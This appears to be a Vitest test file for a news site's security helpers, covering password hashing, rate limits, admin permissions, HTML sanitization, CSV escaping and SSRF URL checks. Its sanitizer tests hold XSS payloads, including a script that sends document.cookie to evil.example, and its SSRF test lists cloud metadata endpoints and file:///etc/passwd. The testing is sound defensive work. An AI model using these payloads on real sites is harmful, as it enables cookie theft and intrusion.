import { describe, it, expect } from 'vitest';
import {
  hashPassword,
  verifyPassword,
  checkLoginRateLimit,
  recordFailedLogin,
  clearLoginRateLimit,
  hasPermission,
  hasAnyRole,
} from '@/lib/auth/session';
import {
  sanitizeEditorialHtml,
  sanitizeSafeHrefOrSrc,
  sanitizePlainText,
  escapeCsvCell,
} from '@/lib/security/sanitize';
import { validateExternalHttpUrl, isPrivateOrReservedIp } from '@/lib/security/ssrf';
import { checkRateLimit, clearRateLimit } from '@/lib/security/rate-limit';
import { timingSafeEqualStr } from '@/lib/security/api-helpers';

describe('Single-Admin Authentication & Session Security Suite', () => {
  it('hashes and verifies passwords securely using bcrypt', async () => {
    const raw = 'SuperSecretPassword@2026';
    const hash = await hashPassword(raw);
    expect(hash).not.toBe(raw);
    expect(hash.startsWith('$2')).toBe(true);

    const isValid = await verifyPassword(raw, hash);
    expect(isValid).toBe(true);

    const isInvalid = await verifyPassword('WrongPassword', hash);
    expect(isInvalid).toBe(false);
  });

  it('enforces rate limiting on repeated failed login attempts from same IP', () => {
    const testIp = '192.168.10.99';
    clearLoginRateLimit(testIp);

    const check1 = checkLoginRateLimit(testIp);
    expect(check1.allowed).toBe(true);

    for (let i = 0; i < 5; i++) {
      recordFailedLogin(testIp);
    }

    const checkBlocked = checkLoginRateLimit(testIp);
    expect(checkBlocked.allowed).toBe(false);
    expect(checkBlocked.remainingAttempts).toBe(0);

    clearLoginRateLimit(testIp);
    expect(checkLoginRateLimit(testIp).allowed).toBe(true);
  });

  it('grants access only to active authenticated admin sessions without multi-role RBAC checks', () => {
    const activeAdmin = {
      id: 'adm-1',
      name: 'admin',
      email: 'admin@nesturejournal.com',
      isActive: true,
    };
    const inactiveAdmin = {
      id: 'adm-2',
      name: 'admin',
      isActive: false,
    };

    expect(hasPermission(activeAdmin, 'article:create')).toBe(true);
    expect(hasPermission(activeAdmin, 'settings:manage')).toBe(true);
    expect(hasAnyRole(activeAdmin, [])).toBe(true);

    expect(hasPermission(inactiveAdmin, 'article:create')).toBe(false);
    expect(hasAnyRole(inactiveAdmin, [])).toBe(false);
    expect(hasPermission(null, 'article:create')).toBe(false);
    expect(hasAnyRole(null, [])).toBe(false);
  });
});

describe('HTML XSS Sanitization Suite', () => {
  it('strips script, iframe, svg, object, and inline event handlers while keeping safe editorial tags', () => {
    const dirty = `
      <h2>Market Outlook 2026</h2>
      <p onclick="alert(1)">Housing demand grew by <strong>14%</strong> in <em>Bengaluru</em>.</p>
      <script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
      <iframe src="https://evil.example/phish"></iframe>
      <svg onload=alert(1)><circle r="10"/></svg>
      <img src="https://cdn.example.com/photo.jpg" onerror="alert('xss')" alt="Tower" />
      <img src="javascript:alert(1)" alt="Bad" />
      <a href="javascript:alert(1)" target="_blank">Bad Link</a>
      <a href="https://propnewstime.com/news" target="_blank">Good Link</a>
      <blockquote>Verified RERA filing</blockquote>
      <table><thead><tr><th>City</th><th>Yield</th></tr></thead><tbody><tr><td>Mumbai</td><td>4.2%</td></tr></tbody></table>
      <ul><li>Grade-A Offices</li><li>Retail Parks</li></ul>
    `;

    const clean = sanitizeEditorialHtml(dirty);

    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/<iframe/i);
    expect(clean).not.toMatch(/<svg/i);
    expect(clean).not.toMatch(/onclick/i);
    expect(clean).not.toMatch(/onerror/i);
    expect(clean).not.toMatch(/onload/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toContain('document.cookie');

    expect(clean).toContain('<h2>Market Outlook 2026</h2>');
    expect(clean).toContain('<strong>14%</strong>');
    expect(clean).toContain('<em>Bengaluru</em>');
    expect(clean).toContain('<blockquote>Verified RERA filing</blockquote>');
    expect(clean).toContain('<table><thead><tr><th>City</th><th>Yield</th></tr></thead>');
    expect(clean).toContain('<ul><li>Grade-A Offices</li><li>Retail Parks</li></ul>');
    expect(clean).toContain('src="https://cdn.example.com/photo.jpg"');
    expect(clean).toContain('href="https://propnewstime.com/news"');
    expect(clean).toContain('rel="noopener noreferrer"');
  });

  it('blocks entity-encoded and control-character obfuscated javascript: URIs', () => {
    expect(sanitizeSafeHrefOrSrc('&#x6a;avascript:alert(1)')).toBeNull();
    expect(sanitizeSafeHrefOrSrc('java\tscript:alert(1)')).toBeNull();
    expect(sanitizeSafeHrefOrSrc('vbscript:msgbox(1)')).toBeNull();
    expect(sanitizeSafeHrefOrSrc('data:text/html,<script>alert(1)</script>')).toBeNull();
    expect(sanitizeSafeHrefOrSrc('//evil.com/redirect')).toBeNull();

    expect(sanitizeSafeHrefOrSrc('https://nesturejournal.com/articles/1')).toBe(
      'https://nesturejournal.com/articles/1'
    );
    expect(sanitizeSafeHrefOrSrc('/uploads/hero.webp')).toBe('/uploads/hero.webp');
  });

  it('neutralizes CSV formula injection and strips HTML from plain text', () => {
    expect(escapeCsvCell('=CMD("calc")')).toBe('"\'=CMD(""calc"")"');
    expect(escapeCsvCell('+1+1')).toBe('"\'+1+1"');
    expect(escapeCsvCell('user@example.com')).toBe('"user@example.com"');
    expect(sanitizePlainText('<b>Hello</b> <script>x</script> World')).toBe('Hello x World');
  });
});

describe('SSRF Protection & URL Validation Suite', () => {
  it('blocks localhost, loopback, metadata, RFC1918 private IPs, and IPv4-mapped IPv6', () => {
    const blockedUrls = [
      'http://localhost:8000/secret',
      'http://127.0.0.1:5432/',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.1/admin',
      'http://192.168.1.50/router',
      'http://172.16.0.1/internal',
      'http://172.31.255.10/internal',
      'http://[::1]:8000/',
      'http://[::ffff:127.0.0.1]/',
      'http://2130706433/',
      'http://0x7f000001/',
      'http://metadata.google.internal/computeMetadata/v1/',
      'file:///etc/passwd',
      'ftp://example.com/data',
      'http://admin:pass@example.com/feed',
      'http://internal-service/api',
    ];

    for (const url of blockedUrls) {
      const res = validateExternalHttpUrl(url);
      expect(res.valid, `Expected ${url} to be blocked`).toBe(false);
    }

    expect(isPrivateOrReservedIp('172.15.0.1')).toBe(false);
    expect(isPrivateOrReservedIp('172.16.0.1')).toBe(true);
    expect(isPrivateOrReservedIp('172.31.0.1')).toBe(true);
    expect(isPrivateOrReservedIp('172.32.0.1')).toBe(false);
  });

  it('allows valid public HTTPS/HTTP editorial URLs and optional relative paths', () => {
    expect(validateExternalHttpUrl('https://propnewstime.com/feed/').valid).toBe(true);
    expect(validateExternalHttpUrl('https://www.reuters.com/business/real-estate/').valid).toBe(true);
    expect(validateExternalHttpUrl('/uploads/sample.webp').valid).toBe(false);
    expect(validateExternalHttpUrl('/uploads/sample.webp', { allowRelativePath: true }).valid).toBe(true);
  });
});

describe('Timing-Safe Secret Comparison & Rate Limiter Suite', () => {
  it('compares secrets in constant time and rejects mismatches or empty secrets', () => {
    expect(timingSafeEqualStr('nesture-secret-2026', 'nesture-secret-2026')).toBe(true);
    expect(timingSafeEqualStr('nesture-secret-2026', 'nesture-secret-2027')).toBe(false);
    expect(timingSafeEqualStr('short', 'much-longer-secret')).toBe(false);
    expect(timingSafeEqualStr('', '')).toBe(false);
  });

  it('enforces generic sliding-window rate limits per key', () => {
    const key = 'test:rate:key';
    clearRateLimit(key);
    expect(checkRateLimit(key, 2, 60_000).allowed).toBe(true);
    expect(checkRateLimit(key, 2, 60_000).allowed).toBe(true);
    const third = checkRateLimit(key, 2, 60_000);
    expect(third.allowed).toBe(false);
    expect(third.remaining).toBe(0);
    clearRateLimit(key);
  });
});
